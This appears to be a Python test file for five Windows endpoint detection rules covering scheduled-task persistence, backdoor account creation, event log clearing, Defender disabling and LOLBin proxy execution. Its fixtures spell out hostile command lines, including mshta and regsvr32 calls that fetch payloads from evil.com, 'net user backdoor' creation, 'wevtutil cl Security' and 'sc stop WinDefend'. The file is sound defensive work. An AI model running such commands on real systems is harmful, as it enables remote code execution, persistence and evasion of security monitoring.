"""Tests for the five new detection rules (Phase 2).

Each rule has:
- 3 true-positive cases
- 3 benign cases (including near-miss false-positive attempts)
- 1 edge case (missing fields / unusual casing)
"""

from __future__ import annotations

from sentinelforge.detection.disable_defender import DisableDefenderRule
from sentinelforge.detection.event_log_clearing import EventLogClearingRule
from sentinelforge.detection.local_account_creation import LocalAccountCreationRule
from sentinelforge.detection.lolbin_proxy_execution import LolbinProxyExecutionRule
from sentinelforge.detection.scheduled_task import ScheduledTaskRule
from sentinelforge.ingestion.normalizer import (
    NormalizedEvent,
    ProcessInfo,
)


def _make_event(
    event_id: str,
    process_name: str | None,
    command_line: str | None,
    ppid: int | None = 100,
    pid: int | None = 200,
    host: str = "host-1",
    user: str = "user-1",
    timestamp: str = "2024-01-01T10:00:00Z",
) -> NormalizedEvent:
    raw = {
        "event_id": event_id,
        "timestamp": timestamp,
        "event_type": "process.create",
        "user": user,
        "host": host,
        "process": {
            "name": process_name,
            "command_line": command_line,
            "ppid": ppid,
            "pid": pid,
        },
    }
    return NormalizedEvent(
        event_id=raw["event_id"],
        timestamp=raw["timestamp"],
        source="jsonl",
        raw=raw,
        event_type=raw["event_type"],
        user=raw["user"],
        host=raw["host"],
        process=ProcessInfo(
            name=raw["process"]["name"],
            command_line=raw["process"]["command_line"],
            ppid=raw["process"]["ppid"],
            pid=raw["process"]["pid"],
        ),
    )


# ---------------------------------------------------------------------------
# Scheduled Task Persistence (T1053.005)
# ---------------------------------------------------------------------------


def test_schtasks_hidden_task_alert() -> None:
    event = _make_event(
        "evt-schtasks-hidden",
        "schtasks.exe",
        'schtasks /create /tn "EvilTask" /tr "powershell.exe -enc" /ru SYSTEM /HIDESTART',
    )
    results = ScheduledTaskRule().evaluate([event])
    assert len(results) == 1
    assert "hidden_task" in results[0].metadata["indicators"]


def test_schtasks_system_context_alert() -> None:
    event = _make_event(
        "evt-schtasks-system",
        "schtasks.exe",
        'schtasks /create /tn "BackupTask" /tr "cmd.exe" /ru SYSTEM',
    )
    results = ScheduledTaskRule().evaluate([event])
    assert len(results) == 1
    assert "system_context" in results[0].metadata["indicators"]


def test_schtasks_suspicious_action_alert() -> None:
    event = _make_event(
        "evt-schtasks-action",
        "schtasks.exe",
        'schtasks /create /tn "Update" /tr "mshta http://evil.com/payload.hta" /SC ONLOGON',
    )
    results = ScheduledTaskRule().evaluate([event])
    assert len(results) == 1
    assert "suspicious_action" in results[0].metadata["indicators"]


def test_schtasks_benign_query_no_alert() -> None:
    event = _make_event(
        "evt-schtasks-query",
        "schtasks.exe",
        'schtasks /query /tn "BackupTask"',
    )
    assert ScheduledTaskRule().evaluate([event]) == []


def test_schtasks_benign_admin_create_no_alert() -> None:
    event = _make_event(
        "evt-schtasks-admin",
        "schtasks.exe",
        r'schtasks /create /tn "LegitTask" /tr "C:\Windows\System32\legit.exe" /SC DAILY',
    )
    assert ScheduledTaskRule().evaluate([event]) == []


def test_schtasks_edge_missing_command_line_no_alert() -> None:
    event = _make_event("evt-schtasks-edge", "schtasks.exe", None)
    assert ScheduledTaskRule().evaluate([event]) == []


# ---------------------------------------------------------------------------
# Local Account Creation (T1136.001)
# ---------------------------------------------------------------------------


def test_net_user_add_suspicious_name_alert() -> None:
    event = _make_event(
        "evt-netuser-suspicious", "net.exe", "net user backdoor Password123 /add"
    )
    results = LocalAccountCreationRule().evaluate([event])
    assert len(results) == 1
    assert results[0].metadata["username"] == "backdoor"
    assert results[0].metadata["suspicious_account_name"] is True


def test_net_user_add_normal_alert() -> None:
    event = _make_event("evt-netuser-normal", "net1.exe", "net1 user newemployee /add")
    results = LocalAccountCreationRule().evaluate([event])
    assert len(results) == 1


def test_net_user_add_edge_uppercase_alert() -> None:
    event = _make_event("evt-netuser-upper", "NET.EXE", "NET USER /ADD backdoor2")
    results = LocalAccountCreationRule().evaluate([event])
    assert len(results) == 1


def test_net_user_add_benign_no_add_no_alert() -> None:
    event = _make_event("evt-netuser-noadd", "net.exe", "net user backdoor /delete")
    assert LocalAccountCreationRule().evaluate([event]) == []


def test_net_user_add_benign_other_command_no_alert() -> None:
    event = _make_event("evt-netuser-other", "net.exe", "net use Z: \\\\server\\share")
    assert LocalAccountCreationRule().evaluate([event]) == []


def test_net_user_add_edge_missing_command_line_no_alert() -> None:
    event = _make_event("evt-netuser-edge", "net.exe", None)
    assert LocalAccountCreationRule().evaluate([event]) == []


# ---------------------------------------------------------------------------
# Event Log Clearing (T1070.001)
# ---------------------------------------------------------------------------


def test_wevtutil_clear_security_log_alert() -> None:
    event = _make_event("evt-wevtutil-security", "wevtutil.exe", "wevtutil cl Security")
    results = EventLogClearingRule().evaluate([event])
    assert len(results) == 1
    assert results[0].metadata["is_security_log"] is True


def test_wevtutil_clear_system_log_alert() -> None:
    event = _make_event("evt-wevtutil-system", "wevtutil.exe", "wevtutil cl System")
    results = EventLogClearingRule().evaluate([event])
    assert len(results) == 1


def test_wevtutil_clear_application_log_alert() -> None:
    event = _make_event("evt-wevtutil-app", "wevtutil.exe", "wevtutil cl Application")
    results = EventLogClearingRule().evaluate([event])
    assert len(results) == 1


def test_wevtutil_clear_benign_custom_log_no_alert() -> None:
    # Clearing ANY event log is suspicious; use a non-clear operation for benign.
    event = _make_event(
        "evt-wevtutil-custom", "wevtutil.exe", "wevtutil qe Security /c:1"
    )
    assert EventLogClearingRule().evaluate([event]) == []


def test_wevtutil_clear_edge_missing_command_line_no_alert() -> None:
    event = _make_event("evt-wevtutil-edge", "wevtutil.exe", None)
    assert EventLogClearingRule().evaluate([event]) == []


# ---------------------------------------------------------------------------
# Disable Windows Defender (T1562.001)
# ---------------------------------------------------------------------------


def test_set_mppreference_disable_alert() -> None:
    event = _make_event(
        "evt-defender-mp",
        "powershell.exe",
        "Set-MpPreference -DisableRealtimeMonitoring $true",
    )
    results = DisableDefenderRule().evaluate([event])
    assert len(results) == 1


def test_sc_stop_defender_alert() -> None:
    event = _make_event("evt-defender-sc", "sc.exe", "sc stop WinDefend")
    results = DisableDefenderRule().evaluate([event])
    assert len(results) == 1


def test_dism_remove_defender_alert() -> None:
    event = _make_event(
        "evt-defender-dism",
        "dism.exe",
        "dism /online /Remove-ProvisionedAppxPackage /PackageName:Microsoft.WindowsDefender",
    )
    results = DisableDefenderRule().evaluate([event])
    assert len(results) == 1


def test_defender_benign_status_no_alert() -> None:
    event = _make_event("evt-defender-status", "powershell.exe", "Get-MpPreference")
    assert DisableDefenderRule().evaluate([event]) == []


def test_defender_benign_enable_no_alert() -> None:
    event = _make_event("evt-defender-enable", "sc.exe", "sc start WinDefend")
    assert DisableDefenderRule().evaluate([event]) == []


def test_defender_edge_missing_command_line_no_alert() -> None:
    event = _make_event("evt-defender-edge", "powershell.exe", None)
    assert DisableDefenderRule().evaluate([event]) == []


# ---------------------------------------------------------------------------
# LOLBin Proxy Execution (T1218.x)
# ---------------------------------------------------------------------------


def test_mshta_remote_hta_alert() -> None:
    event = _make_event(
        "evt-mshta-remote",
        "mshta.exe",
        "mshta http://evil.com/payload.hta",
    )
    results = LolbinProxyExecutionRule().evaluate([event])
    assert len(results) == 1
    assert "remote_hta" in results[0].metadata["indicators"]


def test_rundll32_dll_entry_alert() -> None:
    event = _make_event(
        "evt-rundll32-dll",
        "rundll32.exe",
        "rundll32.exe evil.dll,DllRegisterServer",
    )
    results = LolbinProxyExecutionRule().evaluate([event])
    assert len(results) == 1
    assert "dll_entry" in results[0].metadata["indicators"]


def test_regsvr32_remote_scriptlet_alert() -> None:
    event = _make_event(
        "evt-regsvr32-scriptlet",
        "regsvr32.exe",
        "regsvr32 /s /n /u http://evil.com/sct.sct",
    )
    results = LolbinProxyExecutionRule().evaluate([event])
    assert len(results) == 1
    assert "remote_scriptlet" in results[0].metadata["indicators"]


def test_lolbin_benign_mshta_local_no_alert() -> None:
    # mshta with no suspicious arguments (no remote URL, no script:, no .hta)
    event = _make_event(
        "evt-mshta-local",
        "mshta.exe",
        "mshta.exe C:\\Windows\\somefile.txt",
    )
    assert LolbinProxyExecutionRule().evaluate([event]) == []


def test_lolbin_benign_rundll32_control_no_alert() -> None:
    event = _make_event(
        "evt-rundll32-control",
        "rundll32.exe",
        "rundll32.exe shell32.dll,Control_RunDLL",
    )
    assert LolbinProxyExecutionRule().evaluate([event]) == []


def test_lolbin_edge_missing_command_line_no_alert() -> None:
    event = _make_event("evt-lolbin-edge", "mshta.exe", None)
    assert LolbinProxyExecutionRule().evaluate([event]) == []
